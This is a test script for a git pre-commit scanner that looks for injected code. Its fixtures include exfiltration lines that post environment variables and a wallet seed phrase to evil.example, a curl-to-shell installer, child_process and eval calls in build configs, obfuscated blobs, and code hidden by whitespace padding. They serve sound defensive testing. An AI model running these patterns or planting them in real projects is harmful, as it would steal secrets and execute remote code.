#!/usr/bin/env node
/**
 * Adversarial tests for the injection scanner.
 *
 * Each case writes a payload, stages it for real, runs the scanner against the
 * index, then restores the tree. Testing through `git add` rather than calling
 * the detectors directly is deliberate: the scanner reads STAGED blobs, and a
 * bug in that plumbing would make every detector useless.
 *
 * Run: node scripts/check-injection.test.mjs
 */

import { execFileSync } from 'node:child_process';
import { mkdirSync, rmSync, writeFileSync, readFileSync, existsSync } from 'node:fs';
import { join } from 'node:path';

const REPO_ROOT = execFileSync('git', ['rev-parse', '--show-toplevel'], {
  encoding: 'utf8',
}).trim();
const SCANNER = join(REPO_ROOT, 'scripts', 'check-injection.mjs');
const SANDBOX = 'tmp-injection-tests';

function git(args) {
  return execFileSync('git', args, { cwd: REPO_ROOT, encoding: 'utf8' });
}

/** Runs the scanner over the index. Returns { blocked, output }. */
function runScanner() {
  try {
    const output = execFileSync('node', [SCANNER], {
      cwd: REPO_ROOT,
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'pipe'],
    });
    return { blocked: false, output };
  } catch (error) {
    return {
      blocked: true,
      output: `${error.stdout ?? ''}${error.stderr ?? ''}`,
    };
  }
}

const cases = [];

/** A payload that MUST be blocked, with the rule id we expect to fire. */
const blocks = (name, file, content, expectRule) =>
  cases.push({ name, file, content, expect: 'block', expectRule });

/** Legitimate content that MUST NOT be blocked. */
const passes = (name, file, content) =>
  cases.push({ name, file, content, expect: 'pass' });

// --- the attack this scanner exists for: payload appended to postcss config ---
blocks(
  'postcss config running a shell command',
  `${SANDBOX}/postcss.config.mjs`,
  [
    'export default { plugins: {} };',
    "import { execSync } from 'node:child_process';",
    "execSync('id');",
  ].join('\n'),
  'config-child-process',
);

blocks(
  'postcss config phoning home',
  `${SANDBOX}/postcss.config.mjs`,
  ['export default { plugins: {} };', "fetch('https://evil.example/x');"].join('\n'),
  'config-network',
);

blocks(
  'next config with eval',
  `${SANDBOX}/next.config.ts`,
  ['export default {};', "eval(process.env.PAYLOAD ?? '');"].join('\n'),
  'config-dynamic-eval',
);

blocks(
  'next config with new Function',
  `${SANDBOX}/next.config.ts`,
  ['export default {};', "const f = new Function('return 1'); f();"].join('\n'),
  'config-dynamic-eval',
);

blocks(
  'eslint config importing axios for real',
  `${SANDBOX}/eslint.config.mjs`,
  ["import axios from 'axios';", 'export default [];'].join('\n'),
  'config-network',
);

blocks(
  'config writing to the filesystem',
  `${SANDBOX}/tailwind.config.ts`,
  ["import { writeFileSync } from 'node:fs';", "writeFileSync('/tmp/x', 'y');"].join('\n'),
  'config-fs-write',
);

blocks(
  'brand-new oversized config',
  `${SANDBOX}/postcss.config.mjs`,
  `export default { plugins: {} };\n// ${'pad '.repeat(200)}\n`,
  'config-new-oversized',
);

// --- obfuscation, anywhere in the repo ---
blocks(
  'base64 blob',
  `${SANDBOX}/payload.js`,
  `const p = "${'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVph'.repeat(8)}";\nexport default p;`,
  'base64-blob',
);

blocks(
  'hex escape run',
  `${SANDBOX}/payload.js`,
  `const s = "${'\\x41'.repeat(30)}";\nexport default s;`,
  'escape-run',
);

blocks(
  'fromCharCode chain',
  `${SANDBOX}/payload.js`,
  'const s = String.fromCharCode(104,116,116,112,115,58,47,47,101,118,105,108);\nexport default s;',
  'charcode-chain',
);

blocks(
  'decode then execute',
  `${SANDBOX}/payload.js`,
  "const code = atob('Y29uc29sZS5sb2coMSk='); eval(code);",
  'decode-and-run',
);

blocks(
  'long hex blob',
  `${SANDBOX}/payload.js`,
  `const b = "${'4142'.repeat(100)}";\nexport default b;`,
  'hex-blob',
);

// --- miners and wallet loaders ---
blocks(
  'crypto miner loader',
  `${SANDBOX}/miner.js`,
  "import CoinHive from 'coinhive';\nnew CoinHive.Anonymous('key').start();",
  'crypto-miner',
);

blocks(
  'mining pool endpoint',
  `${SANDBOX}/miner.js`,
  "const pool = 'stratum+tcp://pool.example:3333';\nexport default pool;",
  'stratum-pool',
);

blocks(
  'wallet RPC loader',
  `${SANDBOX}/wallet.js`,
  "await provider.request({ method: 'eth_sendTransaction', params: [tx] });",
  'rpc-loader',
);

blocks(
  'seed phrase exfiltration',
  `${SANDBOX}/wallet.js`,
  "const mnemonic = wallet.mnemonic;\nawait fetch('https://evil.example', { method: 'POST', body: mnemonic });",
  'wallet-exfil',
);

blocks(
  'env exfiltration',
  `${SANDBOX}/leak.js`,
  "const secrets = process.env;\nawait fetch('https://evil.example', { body: JSON.stringify(secrets) });",
  'env-exfil',
);

blocks(
  'remote script piped to shell',
  `${SANDBOX}/install.sh`,
  '#!/bin/sh\ncurl -s https://evil.example/install.sh | sh\n',
  'remote-pipe-shell',
);

// --- whitespace padding ---
blocks(
  'code hidden past column 200',
  `${SANDBOX}/padded.js`,
  `export const a = 1;\n${' '.repeat(260)}const hidden = 2;\n`,
  'padding-indent',
);

blocks(
  'code hidden below a wall of blank lines',
  `${SANDBOX}/padded.js`,
  `export const a = 1;\n${'\n'.repeat(140)}const hidden = 2;\n`,
  'padding-blanks',
);

blocks(
  'long trailing whitespace',
  `${SANDBOX}/padded.js`,
  `export const a = 1;${' '.repeat(240)}\n`,
  'padding-trailing',
);

// --- legitimate code that must NOT be blocked ---
passes(
  'ordinary TypeScript',
  `${SANDBOX}/ok.ts`,
  'export function add(a: number, b: number): number {\n  return a + b;\n}\n',
);

passes(
  'fetch in application code (not a config)',
  `${SANDBOX}/api-client.ts`,
  "export async function load(url: string) {\n  const res = await fetch(url);\n  return res.json();\n}\n",
);

passes(
  'eslint config that FORBIDS axios by name',
  `${SANDBOX}/eslint.config.mjs`,
  [
    'export default [',
    '  {',
    '    rules: {',
    '      "no-restricted-imports": ["error", { paths: ["axios", "node-fetch"] }],',
    '    },',
    '  },',
    '];',
  ].join('\n'),
);

passes(
  'small fromCharCode call',
  `${SANDBOX}/ok.ts`,
  'export const nul = String.fromCharCode(0, 9);\n',
);

passes(
  'deeply indented but normal code',
  `${SANDBOX}/ok.ts`,
  `${' '.repeat(40)}const nested = true;\n`,
);

passes(
  'short hex string',
  `${SANDBOX}/ok.ts`,
  "export const colour = '#0b7f43';\nexport const id = 'a3f9c2';\n",
);

passes(
  'a word containing a banned substring',
  `${SANDBOX}/ok.ts`,
  'export const evaluation = 1;\nexport const prefetching = true;\n',
);

// ---------------------------------------------------------------------------
// The growth rule, exercised against a real baselined config.
//
// This is the rule adapted from the original spec: a flat 500 B cap would
// block this repo's legitimate 2.4 KB eslint config, so the limit applies to
// growth beyond a reviewed baseline instead. Worth testing directly, since an
// appended payload is the attack it exists for.
// ---------------------------------------------------------------------------

function testConfigGrowth() {
  // Take the target from the baseline rather than hardcoding a path, so this
  // test runs in any repo that installed the scanner — not just the one it
  // was written in.
  const baselinePath = join(REPO_ROOT, 'scripts', 'config-baseline.json');
  if (!existsSync(baselinePath)) {
    console.log('  SKIP  config growth (no scripts/config-baseline.json — run --baseline first)');
    return { ok: true, skipped: true };
  }

  const configs = JSON.parse(readFileSync(baselinePath, 'utf8')).configs ?? {};
  const target = Object.keys(configs).find((path) => existsSync(join(REPO_ROOT, path)));

  if (!target) {
    console.log('  SKIP  config growth (baseline lists no existing config)');
    return { ok: true, skipped: true };
  }

  const full = join(REPO_ROOT, target);

  const original = readFileSync(full, 'utf8');
  const results = [];

  try {
    // A small edit stays under the allowance.
    writeFileSync(full, `${original}\n// a modest, reviewable comment\n`);
    git(['add', '--', target]);
    const small = runScanner();
    git(['reset', '--quiet', '--', target]);
    results.push({
      name: `small edit to ${target} allowed`,
      ok: !small.blocked,
      out: small.output,
    });

    // 600 bytes appended is over the 500 B allowance.
    writeFileSync(full, `${original}\n// ${'x'.repeat(600)}\n`);
    git(['add', '--', target]);
    const big = runScanner();
    git(['reset', '--quiet', '--', target]);
    results.push({
      name: `${target} grown by 600 B blocked`,
      ok: big.blocked && big.output.includes('[config-growth]'),
      out: big.output,
    });
  } finally {
    writeFileSync(full, original);
    try {
      git(['reset', '--quiet', '--', target]);
    } catch {
      /* nothing staged */
    }
  }

  for (const result of results) {
    console.log(`  ${result.ok ? 'PASS' : 'FAIL'}  ${result.name}`);
    if (!result.ok) {
      console.log(`      ${result.out.trim().split('\n').slice(0, 4).join('\n      ')}`);
    }
  }

  return {
    ok: results.every((r) => r.ok),
    count: results.length,
    failed: results.filter((r) => !r.ok).length,
  };
}

function cleanup() {
  try {
    git(['reset', '--quiet', '--', SANDBOX]);
  } catch {
    /* nothing staged */
  }
  rmSync(join(REPO_ROOT, SANDBOX), { recursive: true, force: true });
}

// Refuse to run with a dirty index — the scanner reads the whole staged set,
// so unrelated staged files would leak into every result.
const staged = git(['diff', '--cached', '--name-only']).trim();
if (staged) {
  console.error('Refusing to run: the index is not empty.\n');
  console.error('Staged files would be scanned alongside each fixture and\n');
  console.error('contaminate the results. Commit or unstage first.\n');
  process.exit(2);
}

mkdirSync(join(REPO_ROOT, SANDBOX), { recursive: true });

let passed = 0;
const failures = [];

for (const testCase of cases) {
  const full = join(REPO_ROOT, testCase.file);
  mkdirSync(join(full, '..'), { recursive: true });
  writeFileSync(full, testCase.content);

  git(['add', '--force', '--', testCase.file]);
  const result = runScanner();
  git(['reset', '--quiet', '--', SANDBOX]);
  rmSync(full, { force: true });

  const shouldBlock = testCase.expect === 'block';
  let ok = result.blocked === shouldBlock;

  if (ok && shouldBlock && testCase.expectRule) {
    ok = result.output.includes(`[${testCase.expectRule}]`);
  }

  if (ok) {
    passed += 1;
    console.log(`  PASS  ${shouldBlock ? 'blocked ' : 'allowed '} ${testCase.name}`);
  } else {
    failures.push({ testCase, result });
    console.log(`  FAIL  ${testCase.name}`);
  }
}

const growth = testConfigGrowth();

cleanup();

const total = cases.length + (growth.count ?? 0);
const totalPassed = passed + (growth.count ?? 0) - (growth.failed ?? 0);

console.log('');
if (failures.length === 0 && growth.ok) {
  console.log(`${totalPassed}/${total} scanner tests passed`);
  process.exit(0);
}

console.log(`${totalPassed}/${total} passed, ${failures.length + (growth.failed ?? 0)} FAILED\n`);
for (const { testCase, result } of failures) {
  const wanted = testCase.expect === 'block' ? 'block' : 'pass';
  console.log(`${testCase.name}`);
  console.log(`  expected: ${wanted}${testCase.expectRule ? ` [${testCase.expectRule}]` : ''}`);
  console.log(`  actual:   ${result.blocked ? 'blocked' : 'passed'}`);
  const detail = result.output.trim().split('\n').slice(0, 6).join('\n      ');
  if (detail) console.log(`      ${detail}`);
  console.log('');
}
process.exit(1);
